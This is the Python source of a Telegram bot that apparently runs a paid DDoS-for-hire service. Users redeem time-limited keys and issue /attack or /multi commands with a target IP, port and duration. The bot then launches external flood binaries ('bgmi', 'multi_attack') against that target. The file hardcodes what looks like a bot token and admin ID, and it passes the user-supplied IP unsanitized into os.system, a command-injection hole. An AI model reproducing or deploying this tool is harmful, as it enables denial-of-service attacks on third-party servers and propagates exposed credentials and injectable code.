import telebot
import subprocess
import time
import threading
import os
import random
import string
import json
from datetime import datetime, timedelta

TOKEN = "8979715493:AAGZ1KFcvq99IyIRa57emZ8_xeBfN88eVc0"
ADMIN_IDS = ["8690336358"]

bot = telebot.TeleBot(TOKEN)
DATA_FILE = "keys_data.json"

active_attacks = []
MAX_ATTACKS = 1

frames = ["🔥", "💀", "⚡", "🎯", "💥", "🌀", "🌪️", "👻"]

# ========== DATABASE ==========
def load_db():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, 'r') as f:
            return json.load(f)
    return {"users": {}, "keys": []}

def save_db(data):
    with open(DATA_FILE, 'w') as f:
        json.dump(data, f, indent=4)

def is_premium(user_id):
    user_id = str(user_id)
    if user_id in ADMIN_IDS:
        return True
    db = load_db()
    if user_id in db.get("users", {}):
        expiry = datetime.strptime(db["users"][user_id], '%Y-%m-%d %H:%M:%S')
        if expiry > datetime.now():
            return True
    return False

# ========== ATTACK FUNCTIONS ==========
def execute_attack(ip, port, duration):
    os.system(f"./bgmi {ip} {port} {duration} > /dev/null 2>&1 &")

def attack_animation(chat_id, message_id, ip, port, duration):
    start = time.time()
    frame = 0
    while time.time() - start < duration:
        remaining = int(duration - (time.time() - start))
        elapsed = int(time.time() - start)
        percent = int((elapsed / duration) * 20)
        bar = "█" * percent + "░" * (20 - percent)
        text = f"""╔════════════════════════════╗
║     🔥 ATTACK IN PROGRESS    ║
╠════════════════════════════╣
║  Target  : {ip}:{port}
║  Time    : {remaining}s left
║  Status  : {frames[frame % len(frames)]} ACTIVE
╠════════════════════════════╣
║  [{bar}] {elapsed}/{duration}s
╚════════════════════════════╝
💀 POWERED BY BHAT ZUBAIR 💀"""
        try:
            bot.edit_message_text(text, chat_id, message_id, parse_mode="HTML")
        except:
            pass
        frame += 1
        time.sleep(0.5)
    bot.send_message(chat_id, f"✅ ATTACK FINISHED!\n🎯 {ip}:{port}\n💀 BHAT ZUBAIR")

def remove_attack(attack_id, duration):
    time.sleep(duration)
    if attack_id in active_attacks:
        active_attacks.remove(attack_id)

# ========== MULTI ATTACK ==========
def execute_multi(ip, port, duration):
    os.system(f"./multi_attack {ip} {port} {duration} > /dev/null 2>&1 &")

# ========== COMMANDS ==========
@bot.message_handler(commands=['start', 'help'])
def help_cmd(message):
    bot.reply_to(message, """🔥 BHAT ZUBAIR BOT 🔥
━━━━━━━━━━━━━━━━━━━━━━
👑 OWNER: BHAT ZUBAIR | @kryvexo
━━━━━━━━━━━━━━━━━━━━━━
⚔️ ATTACK:
/attack IP PORT TIME - UDP ONLY
/multi IP PORT TIME - UDP+TCP

🔑 KEYS:
/genkey 24h 5 - GENERATE 5 KEYS (24 HOURS)
/genkey 1d 3 - GENERATE 3 KEYS (1 DAY)
/redeem KEY - REDEEM KEY

👤 USER:
/myinfo - CHECK STATUS

━━━━━━━━━━━━━━━━━━━━━━
💀 POWERED BY BHAT ZUBAIR 💀""")

@bot.message_handler(commands=['attack'])
def attack_cmd(message):
    user_id = str(message.from_user.id)
    if not is_premium(user_id):
        bot.reply_to(message, "❌ NO ACCESS! Use /redeem KEY")
        return
    
    if len(active_attacks) >= MAX_ATTACKS:
        bot.reply_to(message, "❌ Attack already running! Wait.")
        return
    
    parts = message.text.split()
    if len(parts) != 4:
        bot.reply_to(message, "❌ /attack IP PORT TIME")
        return
    
    ip, port, duration = parts[1], parts[2], parts[3]
    try:
        duration = int(duration)
        port = int(port)
        if duration < 10 or duration > 300:
            bot.reply_to(message, "❌ Time 10-300 sec")
            return
    except:
        bot.reply_to(message, "❌ Invalid input")
        return
    
    attack_id = f"{user_id}_{int(time.time())}"
    active_attacks.append(attack_id)
    
    msg = bot.reply_to(message, f"🚀 ATTACKING {ip}:{port} for {duration}s")
    
    threading.Thread(target=execute_attack, args=(ip, port, duration)).start()
    threading.Thread(target=attack_animation, args=(message.chat.id, msg.message_id, ip, port, duration)).start()
    threading.Thread(target=remove_attack, args=(attack_id, duration)).start()
    
    bot.send_message(message.chat.id, f"✅ ATTACK SENT!\n🎯 {ip}:{port}\n⏱️ {duration}s")

@bot.message_handler(commands=['multi'])
def multi_cmd(message):
    user_id = str(message.from_user.id)
    if not is_premium(user_id):
        bot.reply_to(message, "❌ NO ACCESS! Use /redeem KEY")
        return
    
    parts = message.text.split()
    if len(parts) != 4:
        bot.reply_to(message, "❌ /multi IP PORT TIME")
        return
    
    ip, port, duration = parts[1], parts[2], parts[3]
    try:
        duration = int(duration)
        port = int(port)
    except:
        bot.reply_to(message, "❌ Invalid input")
        return
    
    threading.Thread(target=execute_multi, args=(ip, port, duration)).start()
    bot.reply_to(message, f"✅ UDP+TCP ATTACK!\n🎯 {ip}:{port}\n⏱️ {duration}s")

# ========== KEY SYSTEM ==========
@bot.message_handler(commands=['genkey'])
def genkey_cmd(message):
    user_id = str(message.from_user.id)
    if user_id not in ADMIN_IDS:
        bot.reply_to(message, "❌ Admin only!")
        return
    
    parts = message.text.split()
    if len(parts) < 2:
        bot.reply_to(message, "❌ /genkey 24h 5\n/genkey 1d 3\n/genkey 7d 2")
        return
    
    time_input = parts[1]
    amount = int(parts[2]) if len(parts) > 2 else 1
    
    # Parse time
    if time_input.endswith('h'):
        hours = int(time_input[:-1])
    elif time_input.endswith('d'):
        hours = int(time_input[:-1]) * 24
    else:
        hours = int(time_input)
    
    db = load_db()
    keys = []
    for _ in range(amount):
        key = "DRX-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=10))
        db["keys"].append({"key": key, "hours": hours, "used": False})
        keys.append(key)
    save_db(db)
    
    bot.reply_to(message, f"🔑 {amount} KEYS GENERATED!\n━━━━━━━━━━━━━━━━━━━━━━\n" + "\n".join(keys) + f"\n━━━━━━━━━━━━━━━━━━━━━━\n⏰ {hours} HOURS")

@bot.message_handler(commands=['redeem'])
def redeem_cmd(message):
    user_id = str(message.from_user.id)
    parts = message.text.split()
    if len(parts) != 2:
        bot.reply_to(message, "❌ /redeem DRX-XXXXXX")
        return
    
    key = parts[1]
    db = load_db()
    
    for k in db.get("keys", []):
        if k["key"] == key and not k["used"]:
            k["used"] = True
            expiry = datetime.now() + timedelta(hours=k["hours"])
            db["users"][user_id] = expiry.strftime('%Y-%m-%d %H:%M:%S')
            save_db(db)
            bot.reply_to(message, f"✅ KEY REDEEMED!\n🎉 ACCESS UNTIL: {expiry.strftime('%Y-%m-%d %H:%M:%S')}")
            return
    
    bot.reply_to(message, "❌ INVALID OR USED KEY!")

@bot.message_handler(commands=['myinfo'])
def myinfo_cmd(message):
    user_id = str(message.from_user.id)
    if is_premium(user_id):
        if user_id in ADMIN_IDS:
            bot.reply_to(message, "👑 ADMIN ACCESS\n✅ LIFETIME\n💀 BHAT ZUBAIR")
        else:
            db = load_db()
            expiry = db["users"][user_id]
            exp_dt = datetime.strptime(expiry, '%Y-%m-%d %H:%M:%S')
            remaining = exp_dt - datetime.now()
            days = remaining.days
            hours = remaining.seconds // 3600
            bot.reply_to(message, f"✅ PREMIUM USER\n📅 EXPIRES: {expiry}\n⏳ {days}d {hours}h LEFT")
    else:
        bot.reply_to(message, "❌ FREE USER\nUse /redeem KEY to activate")

print("🔥 BHAT ZUBAIR BOT STARTED!")
print("💀 /genkey | /redeem | /myinfo ADDED!")
bot.polling()
